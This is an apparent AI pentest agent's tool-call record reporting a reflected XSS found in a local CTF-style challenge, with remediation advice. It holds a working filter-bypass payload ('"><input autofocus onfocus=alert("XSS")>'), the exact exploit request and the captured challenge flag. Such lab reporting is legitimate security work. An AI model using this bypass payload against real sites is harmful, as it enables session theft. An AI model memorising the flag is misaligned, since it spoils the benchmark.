# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"将已确认的反射型 XSS 上报风险库","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"HTTP 200，body_size=993，solution-text 变为 success_star + Congratulations! Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}；响应中畸形 HTML：\u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \"\u003e\u003cinput autofocus onfocus=alert(\"XSS\")\u003e\u003e。对照：name=AA 返回 \"Oops! You did an alert with TypeError...\"；name=%3Cimg+src%3Dx+onload%3D... 返回 \"Sorry you can't use: 'onload'\"。","parameter":"name (GET query)","payload":"\"\u003e\u003cinput autofocus onfocus=alert(\"XSS\")\u003e","reproduction":"1. GET /page -\u003e 返回含 \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e 的表单页面。\n2. GET /page?name=x 确认 name 未做 HTML 转义，原样插入 input 标签属性区。\n3. 提交 GET /page?name=%22%3E%3Cinput+autofocus+onfocus%3Dalert%28%22XSS%22%29%3E。\n4. 服务端无头浏览器加载页面后 autofocus 触发 onfocus，执行 alert(\"XSS\")，页面返回 Congratulations 及 flag。","request":"GET /page?name=%22%3E%3Cinput+autofocus+onfocus%3Dalert%28%22XSS%22%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32915\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n","response-file":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-090006_pid481651/temp/http-response-2253703111.txt","severity":"high","solution":"对 name 参数做 HTML 实体编码（\u0026lt; \u0026gt; \u0026quot;）后再插入属性上下文；避免把用户输入直接拼接到标签内部；保持 X-XSS-Protection 与 CSP 策略。","summary":"GET /page 的 name 参数未做 HTML 转义即拼接进 \u003cinput ... \u003e 标签属性区，攻击者可闭合标签注入任意 HTML/属性。已验证注入 \"\"\u003e\u003cinput autofocus onfocus=alert(\"XSS\")\u003e 可在页面加载时自动执行任意 JavaScript（服务端无头浏览器确认 alert 参数为 XSS），属于反射型 XSS，可窃取会话、伪造页面内容。黑名单（'、script、svg、onerror、onload）可被 autofocus/onfocus 绕过。","target":"http://127.0.0.1:32915/page","title":"反射型 XSS（name 参数属性上下文注入）/ Reflected XSS via name parameter","type":"xss"},"identifier":"report_reflected_xss"}
```

